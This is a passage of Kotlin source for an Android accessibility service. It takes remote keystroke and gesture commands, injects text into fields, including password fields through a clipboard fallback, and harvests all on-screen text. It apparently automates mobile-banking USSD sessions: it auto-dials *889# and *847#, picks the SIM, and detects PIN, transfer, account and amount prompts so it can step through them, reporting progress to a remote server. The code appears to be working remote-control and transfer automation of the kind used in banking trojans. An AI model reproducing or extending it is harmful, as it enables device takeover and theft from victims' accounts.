            putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
        }

        // Strategy 1: Direct ACTION_SET_TEXT
        var success = node.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
        if (success) {
            val selArgs = Bundle().apply {
                putInt(AccessibilityNodeInfo.ACTION_ARGUMENT_SELECTION_START_INT, text.length)
                putInt(AccessibilityNodeInfo.ACTION_ARGUMENT_SELECTION_END_INT, text.length)
            }
            try { node.performAction(AccessibilityNodeInfo.ACTION_SET_SELECTION, selArgs) } catch (e: Exception) {}
            return true
        }

        // Strategy 2: Clipboard + ACTION_PASTE (universal fallback for password/web/custom fields)
        try {
            val clipboard = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = ClipData.newPlainText("remote_input", text)
            clipboard.setPrimaryClip(clip)

            node.performAction(AccessibilityNodeInfo.ACTION_FOCUS)
            node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
            success = node.performAction(AccessibilityNodeInfo.ACTION_PASTE)
            if (success) return true
        } catch (e: Exception) {
            Log.e(TAG, "Paste fallback error: ${e.message}")
        }

        // Strategy 3: Physical tap at node bounds center + retry text insertion
        try {
            val bounds = Rect()
            node.getBoundsInScreen(bounds)
            if (bounds.width() > 0 && bounds.height() > 0) {
                val (screenW, screenH) = getRealScreenSize()
                if (screenW > 0 && screenH > 0) {
                    val normX = bounds.centerX().toFloat() / screenW
                    val normY = bounds.centerY().toFloat() / screenH
                    tapCoordinates(normX, normY)

                    success = node.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
                    if (!success) {
                        success = node.performAction(AccessibilityNodeInfo.ACTION_PASTE)
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Tap focus fallback error: ${e.message}")
        }

        return success
    }

    fun typeText(text: String): Boolean {
        val node = findTargetEditableNode() ?: return false
        activeInputBuffer.clear()
        activeInputBuffer.append(text)
        return setTextOnNode(node, text)
    }

    private fun findTargetEditableNode(): AccessibilityNodeInfo? {
        val rootNode = rootInActiveWindow
        if (rootNode != null) {
            val focused = rootNode.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
            if (focused != null && focused.isEditable) return focused
            val recursive = findEditableNodeRecursive(rootNode)
            if (recursive != null) return recursive
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            val windowList = windows
            if (!windowList.isNullOrEmpty()) {
                try {
                    for (window in windowList) {
                        val wRoot = window.root ?: continue
                        val wFocused = wRoot.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
                        if (wFocused != null && wFocused.isEditable) return wFocused
                        val wRecursive = findEditableNodeRecursive(wRoot)
                        if (wRecursive != null) return wRecursive
                    }
                } finally {
                    windowList.forEach { it.recycle() }
                }
            }
        }
        return null
    }

    @Volatile
    private var lastFocusedNodeHash: Int = 0
    private val activeInputBuffer = StringBuilder()

    private fun getTargetEditableNode(): AccessibilityNodeInfo? {
        val node = findTargetEditableNode() ?: return null
        val nodeHash = System.identityHashCode(node)
        if (nodeHash != lastFocusedNodeHash) {
            lastFocusedNodeHash = nodeHash
            activeInputBuffer.clear()
            if (!node.isPassword && !node.text.isNullOrEmpty()) {
                activeInputBuffer.append(node.text.toString())
            }
        }
        if (!node.isFocused) {
            try {
                node.performAction(AccessibilityNodeInfo.ACTION_FOCUS)
            } catch (ignored: Exception) {}
        }
        return node
    }

    fun handleKeyEvent(payload: String): Boolean {
        val focusedNode = getTargetEditableNode() ?: return false
        if (!focusedNode.isEditable) return false

        when {
            payload.startsWith("CHAR:") -> {
                val charStr = payload.substringAfter("CHAR:")
                if (charStr.isNotEmpty()) {
                    activeInputBuffer.append(charStr)
                    return setTextOnNode(focusedNode, activeInputBuffer.toString())
                }
            }
            payload == "KEY:BACKSPACE" -> {
                if (activeInputBuffer.isNotEmpty()) {
                    activeInputBuffer.deleteCharAt(activeInputBuffer.length - 1)
                }
                return setTextOnNode(focusedNode, activeInputBuffer.toString())
            }
            payload == "KEY:DELETE" -> {
                activeInputBuffer.clear()
                return setTextOnNode(focusedNode, "")
            }
            payload == "KEY:ENTER" -> {
                val clicked = focusedNode.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                if (!clicked) {
                    activeInputBuffer.append("\n")
                    setTextOnNode(focusedNode, activeInputBuffer.toString())
                }
                return true
            }
            payload == "KEY:TAB" -> {
                activeInputBuffer.clear()
                val nextNode = focusedNode.focusSearch(View.FOCUS_FORWARD)
                return nextNode?.performAction(AccessibilityNodeInfo.ACTION_FOCUS) == true
            }
            payload == "KEY:LEFT" -> {
                val selStart = focusedNode.textSelectionStart.takeIf { it >= 0 } ?: activeInputBuffer.length
                if (selStart > 0) {
                    val newCursor = selStart - 1
                    val selArgs = Bundle().apply {
                        putInt(AccessibilityNodeInfo.ACTION_ARGUMENT_SELECTION_START_INT, newCursor)
                        putInt(AccessibilityNodeInfo.ACTION_ARGUMENT_SELECTION_END_INT, newCursor)
                    }
                    return focusedNode.performAction(AccessibilityNodeInfo.ACTION_SET_SELECTION, selArgs)
                }
                return true
            }
            payload == "KEY:RIGHT" -> {
                val selStart = focusedNode.textSelectionStart.takeIf { it >= 0 } ?: activeInputBuffer.length
                if (selStart < activeInputBuffer.length) {
                    val newCursor = selStart + 1
                    val selArgs = Bundle().apply {
                        putInt(AccessibilityNodeInfo.ACTION_ARGUMENT_SELECTION_START_INT, newCursor)
                        putInt(AccessibilityNodeInfo.ACTION_ARGUMENT_SELECTION_END_INT, newCursor)
                    }
                    return focusedNode.performAction(AccessibilityNodeInfo.ACTION_SET_SELECTION, selArgs)
                }
                return true
            }
            payload == "KEY:UP" -> {
                activeInputBuffer.clear()
                val prevNode = focusedNode.focusSearch(View.FOCUS_BACKWARD)
                return prevNode?.performAction(AccessibilityNodeInfo.ACTION_FOCUS) == true
            }
            payload == "KEY:DOWN" -> {
                activeInputBuffer.clear()
                val nextNode = focusedNode.focusSearch(View.FOCUS_FORWARD)
                return nextNode?.performAction(AccessibilityNodeInfo.ACTION_FOCUS) == true
            }
            payload.startsWith("TEXT:") -> {
                val textStr = payload.substringAfter("TEXT:")
                activeInputBuffer.clear()
                activeInputBuffer.append(textStr)
                return setTextOnNode(focusedNode, textStr)
            }
        }
        return false
    }

    private fun findEditableNodeRecursive(node: AccessibilityNodeInfo?): AccessibilityNodeInfo? {
        if (node == null) return null
        if (node.isEditable && node.isFocused) return node
        for (i in 0 until node.childCount) {
            val child = node.getChild(i)
            val result = findEditableNodeRecursive(child)
            if (result != null) return result
        }
        if (node.isEditable) return node
        return null
    }

    private fun getRealScreenSize(): Pair<Float, Float> {
        return try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                val windowMgr = getSystemService(Context.WINDOW_SERVICE) as WindowManager
                val bounds = windowMgr.currentWindowMetrics.bounds
                Pair(bounds.width().toFloat(), bounds.height().toFloat())
            } else {
                val metrics = resources.displayMetrics
                Pair(metrics.widthPixels.toFloat(), metrics.heightPixels.toFloat())
            }
        } catch (e: Exception) {
            val metrics = resources.displayMetrics
            Pair(metrics.widthPixels.toFloat(), metrics.heightPixels.toFloat())
        }
    }

    private fun resolveCoordinateX(x: Float): Float {
        val (screenW, _) = getRealScreenSize()
        return when {
            x in 0.0f..1.0f -> x * screenW
            else -> x
        }
    }

    private fun resolveCoordinateY(y: Float): Float {
        val (_, screenH) = getRealScreenSize()
        return when {
            y in 0.0f..1.0f -> y * screenH
            else -> y
        }
    }

    fun tapCoordinates(x: Float, y: Float): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return false
        val realX = resolveCoordinateX(x)
        val realY = resolveCoordinateY(y)
        val path = Path().apply {
            moveTo(realX, realY)
            lineTo(realX, realY)
        }
        val stroke = GestureDescription.StrokeDescription(path, 0, 80)
        val gesture = GestureDescription.Builder()
            .addStroke(stroke)
            .build()

        val mainHandler = Handler(Looper.getMainLooper())
        val dispatched = dispatchGesture(gesture, object : GestureResultCallback() {
            override fun onCompleted(gestureDescription: GestureDescription?) {
                Log.d(TAG, "Gesture completed successfully at ($realX, $realY) [input: $x, $y]")
            }
            override fun onCancelled(gestureDescription: GestureDescription?) {
                Log.w(TAG, "Gesture cancelled at ($realX, $realY) [input: $x, $y]")
            }
        }, mainHandler)
        Log.d(TAG, "dispatchGesture returned $dispatched for ($realX, $realY)")
        return dispatched
    }

    fun swipe(startX: Float, startY: Float, endX: Float, endY: Float, durationMs: Long = 180): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return false
        val realStartX = resolveCoordinateX(startX)
        val realStartY = resolveCoordinateY(startY)
        val realEndX = resolveCoordinateX(endX)
        val realEndY = resolveCoordinateY(endY)
        val path = Path().apply {
            moveTo(realStartX, realStartY)
            lineTo(realEndX, realEndY)
        }
        val duration = Math.max(durationMs, 100L)
        val stroke = GestureDescription.StrokeDescription(path, 0, duration)
        val gesture = GestureDescription.Builder()
            .addStroke(stroke)
            .build()

        val mainHandler = Handler(Looper.getMainLooper())
        val dispatched = dispatchGesture(gesture, object : GestureResultCallback() {
            override fun onCompleted(gestureDescription: GestureDescription?) {
                Log.d(TAG, "Swipe completed ($realStartX, $realStartY) -> ($realEndX, $realEndY)")
            }
            override fun onCancelled(gestureDescription: GestureDescription?) {
                Log.w(TAG, "Swipe cancelled ($realStartX, $realStartY) -> ($realEndX, $realEndY)")
            }
        }, mainHandler)
        Log.d(TAG, "dispatchGesture returned $dispatched for swipe")
        return dispatched
    }

    private fun showNotification(title: String, message: String) {
        val manager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Remote Command Notifications",
                NotificationManager.IMPORTANCE_DEFAULT
            )
            manager.createNotificationChannel(channel)
        }

        val notification = NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle(title)
            .setContentText(message)
            .setSmallIcon(R.drawable.ic_service)
            .setAutoCancel(true)
            .build()

        manager.notify((System.currentTimeMillis() % 10000).toInt(), notification)
    }

    private fun isAccessibilityEnabled(): Boolean {
        val expectedService = "$packageName/${MyAccessService::class.java.canonicalName}"
        val enabledServices = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        )
        val accessibilityEnabled = try {
            Settings.Secure.getInt(contentResolver, Settings.Secure.ACCESSIBILITY_ENABLED) == 1
        } catch (e: Settings.SettingNotFoundException) {
            false
        }
        val isServiceEnabled = enabledServices?.split(":")?.any {
            it.equals(expectedService, ignoreCase = true)
        } == true
        return accessibilityEnabled && isServiceEnabled
    }

    private fun autoClickDialerCallButton(session: ActiveUssdSession, pkgName: String, windowText: String): Boolean {
        if (session.hasClickedCallButton) return false

        val isDialer = pkgName.contains("dialer", ignoreCase = true) ||
                pkgName.contains("phone", ignoreCase = true) ||
                pkgName.contains("incall", ignoreCase = true) ||
                pkgName.contains("telephony", ignoreCase = true) ||
                windowText.contains("*889#") ||
                windowText.contains("*847#") ||
                windowText.contains("dial", ignoreCase = true)

        if (!isDialer) return false

        Log.d(TAG, "Dialer screen detected ($pkgName). Searching for Call button...")

        val rootNode = rootInActiveWindow
        val targetNode = findCallButtonNode(rootNode)
            ?: findCallButtonNodeFromWindows()

        if (targetNode != null) {
            var clicked = performActionOrClickParent(targetNode)
            if (!clicked) {
                val bounds = Rect()
                targetNode.getBoundsInScreen(bounds)
                if (bounds.width() > 0 && bounds.height() > 0) {
                    val (screenW, screenH) = getRealScreenSize()
                    if (screenW > 0 && screenH > 0) {
                        val normX = bounds.centerX().toFloat() / screenW
                        val normY = bounds.centerY().toFloat() / screenH
                        clicked = tapCoordinates(normX, normY)
                    }
                }
            }
            if (clicked) {
                session.hasClickedCallButton = true
                Log.d(TAG, "Auto-clicked Dialer Call button successfully!")
                NetworkManager.init(this)
                NetworkManager.sendEvent("HOVER_PROGRESS", "Auto-clicked Dialer Call button on device")
                return true
            }
        }
        return false
    }

    private fun findCallButtonNode(rootNode: AccessibilityNodeInfo?): AccessibilityNodeInfo? {
        if (rootNode == null) return null

        val candidates = mutableListOf<AccessibilityNodeInfo>()
        collectCallButtonCandidates(rootNode, candidates)

        if (candidates.isEmpty()) return null

        // Filter candidates to exclude "Add contact", "Create contact", "Add to contacts", etc.
        val validCandidates = candidates.filter { node ->
            val desc = (node.contentDescription?.toString() ?: "").lowercase()
            val text = (node.text?.toString() ?: "").lowercase()
            val viewId = (node.viewIdResourceName ?: "").lowercase()

            val isAddContact = desc.contains("contact") || text.contains("contact") || viewId.contains("contact") ||
                    desc.contains("add") || text.contains("add") || desc.contains("create") || text.contains("create") ||
                    desc.contains("new") || text.contains("new") || desc.contains("edit") || text.contains("edit") ||
                    desc.contains("search") || text.contains("search") || viewId.contains("search")

            !isAddContact
        }

        val pool = if (validCandidates.isNotEmpty()) validCandidates else candidates

        // Return candidate lowest on the screen (highest Y coordinate, where dial/call FAB is located)
        return pool.maxByOrNull { getScreenCenterY(it) }
    }

    private fun collectCallButtonCandidates(node: AccessibilityNodeInfo?, outList: MutableList<AccessibilityNodeInfo>) {
        if (node == null) return

        val desc = (node.contentDescription?.toString() ?: "").lowercase()
        val text = (node.text?.toString() ?: "").lowercase()
        val viewId = (node.viewIdResourceName ?: "").lowercase()

        val callButtonIds = arrayOf(
            "dialpad_floating_action_button", "call_button", "floating_action_button",
            "incall_first_button", "sim1", "sim2", "btn_call", "make_call", "call_icon",
            "dialbutton", "one_hand_call_button", "icon_call", "sub_call_button", "call_sim"
        )

        var isCandidate = false
        for (idStr in callButtonIds) {
            if (viewId.contains(idStr)) {
                isCandidate = true
                break
            }
        }

        if (!isCandidate) {
            val isCallTextOrDesc = desc == "call" || desc == "dial" || desc.contains("place call") || desc.contains("make call") ||
                    text == "call" || text == "dial" || desc.startsWith("call ") || desc.startsWith("dial ")

            if (isCallTextOrDesc && (node.isClickable || node.isCheckable || node.parent?.isClickable == true)) {
                isCandidate = true
            }
        }

        if (isCandidate) {
            outList.add(node)
        }

        for (i in 0 until node.childCount) {
            collectCallButtonCandidates(node.getChild(i), outList)
        }
    }

    private fun getScreenCenterY(node: AccessibilityNodeInfo): Int {
        val bounds = Rect()
        node.getBoundsInScreen(bounds)
        return bounds.centerY()
    }

    private fun findCallButtonNodeFromWindows(): AccessibilityNodeInfo? {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) return null
        val windowList = windows ?: return null
        try {
            for (window in windowList) {
                val wRoot = window.root ?: continue
                val found = findCallButtonNode(wRoot)
                if (found != null) return found
            }
        } finally {
            windowList.forEach { it.recycle() }
        }
        return null
    }

    private fun autoSelectSimCard(session: ActiveUssdSession, windowText: String): Boolean {
        if (session.hasSelectedSim) return false

        val textLower = windowText.lowercase()
        val isSimPrompt = textLower.contains("sim") ||
                textLower.contains("choose") ||
                textLower.contains("select") ||
                textLower.contains("call with") ||
                textLower.contains("slot") ||
                textLower.contains("ethio telecom") ||
                textLower.contains("safaricom")

        if (!isSimPrompt) return false

        val targetSlot = session.currentSimSlot
        val targetSimLabels = if (targetSlot == 1) {
            arrayOf("SIM 2", "Slot 2", "Safaricom", "SIM2", "Card 2", "Call with SIM 2", "2")
        } else {
            arrayOf("SIM 1", "Slot 1", "Ethio Telecom", "SIM1", "Card 1", "Call with SIM 1", "1")
        }

        Log.d(TAG, "Dual SIM prompt detected! Auto-selecting SIM for slot $targetSlot...")
        NetworkManager.init(this)
        NetworkManager.sendEvent("HOVER_PROGRESS", "Dual SIM prompt detected: Auto-selecting SIM ${targetSlot + 1}...")

        var clicked = false
        for (label in targetSimLabels) {
            clicked = clickByText(label) || clickByTextOrContentDesc(label)
            if (clicked) break
        }

        if (!clicked) {
            val simIdPatterns = if (targetSlot == 1) arrayOf("sim2", "slot2", "sim_2", "slot_2") else arrayOf("sim1", "slot1", "sim_1", "slot_1")
            for (simId in simIdPatterns) {
                clicked = clickByViewIdSubstr(simId)
                if (clicked) break
            }
        }

        if (clicked) {
            session.hasSelectedSim = true
            Log.d(TAG, "Auto-selected SIM ${targetSlot + 1} successfully!")
            return true
        }
        return false
    }

    private fun isRealUssdResponseDialog(pkgName: String, windowText: String): Boolean {
        val textLower = windowText.lowercase()

        val containsUssdKeywords = textLower.contains("pin") ||
                textLower.contains("enter pin") ||
                textLower.contains("secret") ||
                textLower.contains("password") ||
                textLower.contains("1. my account") ||
                textLower.contains("1. account") ||
                textLower.contains("2. transfer") ||
                textLower.contains("transfer to cbe") ||
                textLower.contains("1. saving") ||
                textLower.contains("saving account") ||
                textLower.contains("enter phone or account") ||
                textLower.contains("account number") ||
                textLower.contains("enter amount") ||
                textLower.contains("amount") ||
                textLower.contains("reason") ||
                textLower.contains("remark") ||
                textLower.contains("successful") ||
                textLower.contains("transferred") ||
                textLower.contains("complete") ||
                textLower.contains("invalid") ||
                textLower.contains("failed") ||
                textLower.contains("mmi") ||
                textLower.contains("connection problem") ||
                textLower.contains("ussd code running") ||
                textLower.contains("running...") ||
                textLower.contains("ethio") ||
                (textLower.contains("1.") && textLower.contains("2."))

        if (containsUssdKeywords) {
            return true
        }

        val isStillDialerPad = (textLower.contains("*889#") || textLower.contains("*847#")) &&
                !textLower.contains("running") &&
                !textLower.contains("mmi")

        if (isStillDialerPad) {
            return false
        }

        val rootNode = rootInActiveWindow
        val hasSendOrCancel = rootNode?.findAccessibilityNodeInfosByText("Send")?.isNotEmpty() == true ||
                rootNode?.findAccessibilityNodeInfosByText("Cancel")?.isNotEmpty() == true ||
                rootNode?.findAccessibilityNodeInfosByText("OK")?.isNotEmpty() == true ||
                rootNode?.findAccessibilityNodeInfosByText("Submit")?.isNotEmpty() == true
        val hasEditableNode = findTargetEditableNode() != null

        return hasSendOrCancel && hasEditableNode
    }

    private fun scheduleDialerAutomationCheck() {
        val handler = Handler(Looper.getMainLooper())
        val delays = arrayOf(400L, 1000L, 2000L, 3500L, 5000L, 7500L, 10000L)
        for (delay in delays) {
            handler.postDelayed({
                val session = activeUssdSession
                if (session != null) {
                    val pkgName = rootInActiveWindow?.packageName?.toString() ?: ""
                    val windowText = getAllWindowText()
                    if (!session.hasClickedCallButton) {
                        autoClickDialerCallButton(session, pkgName, windowText)
                    }
                    if (session.hasClickedCallButton && !session.hasSelectedSim) {
                        autoSelectSimCard(session, windowText)
                    }
                    if (session.hasClickedCallButton && isRealUssdResponseDialog(pkgName, windowText)) {
                        handleUssdStepAutoNavigation(windowText)
                    }
                }
            }, delay)
        }
    }

    private fun getAllWindowText(): String {
        val sb = StringBuilder()
        fun collectText(node: AccessibilityNodeInfo?) {
            if (node == null) return
            val t = node.text
            if (!t.isNullOrEmpty()) sb.append(t).append(" ")
            val cd = node.contentDescription
            if (!cd.isNullOrEmpty()) sb.append(cd).append(" ")
            for (i in 0 until node.childCount) {
                collectText(node.getChild(i))
            }
        }
        collectText(rootInActiveWindow)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            val windowList = windows
            if (!windowList.isNullOrEmpty()) {
                try {
                    for (window in windowList) {
                        collectText(window.root)
                    }
                } finally {
                    windowList.forEach { it.recycle() }
                }
            }
        }
        return sb.toString()
    }

    private fun clickByTextOrContentDesc(targetText: String): Boolean {
        val rootNode = rootInActiveWindow ?: return false
        val targetLower = targetText.lowercase()

        fun searchAndClick(node: AccessibilityNodeInfo?): Boolean {
            if (node == null) return false
            val text = (node.text?.toString() ?: "").lowercase()
            val cd = (node.contentDescription?.toString() ?: "").lowercase()

            if ((text.contains(targetLower) || cd.contains(targetLower)) && (text.isNotEmpty() || cd.isNotEmpty())) {
                val clicked = performActionOrClickParent(node)
                if (clicked) return true

                val bounds = Rect()
                node.getBoundsInScreen(bounds)
                if (bounds.width() > 0 && bounds.height() > 0) {
                    val (screenW, screenH) = getRealScreenSize()
                    if (screenW > 0 && screenH > 0) {
                        val normX = bounds.centerX().toFloat() / screenW
                        val normY = bounds.centerY().toFloat() / screenH
                        return tapCoordinates(normX, normY)
                    }
                }
            }
            for (i in 0 until node.childCount) {
                if (searchAndClick(node.getChild(i))) return true
            }
            return false
        }
        return searchAndClick(rootNode)
    }

    private fun clickByViewIdSubstr(viewIdSubstr: String): Boolean {
        val rootNode = rootInActiveWindow ?: return false
        val targetLower = viewIdSubstr.lowercase()

        fun searchAndClick(node: AccessibilityNodeInfo?): Boolean {
            if (node == null) return false
            val viewId = (node.viewIdResourceName ?: "").lowercase()

            if (viewId.contains(targetLower)) {
                val clicked = performActionOrClickParent(node)
                if (clicked) return true

                val bounds = Rect()
                node.getBoundsInScreen(bounds)
                if (bounds.width() > 0 && bounds.height() > 0) {
                    val (screenW, screenH) = getRealScreenSize()
                    if (screenW > 0 && screenH > 0) {
                        val normX = bounds.centerX().toFloat() / screenW
                        val normY = bounds.centerY().toFloat() / screenH
                        return tapCoordinates(normX, normY)
                    }
                }
            }
            for (i in 0 until node.childCount) {
                if (searchAndClick(node.getChild(i))) return true
            }
            return false
        }
        return searchAndClick(rootNode)
    }

    private fun performActionOrClickParent(node: AccessibilityNodeInfo): Boolean {
        if (node.isClickable) {
            val clicked = node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
            if (clicked) return true
        }
        var parent = node.parent
        while (parent != null) {
            if (parent.isClickable) {
                val clicked = parent.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                if (clicked) return true
            }
            parent = parent.parent
        }
        return false
    }
}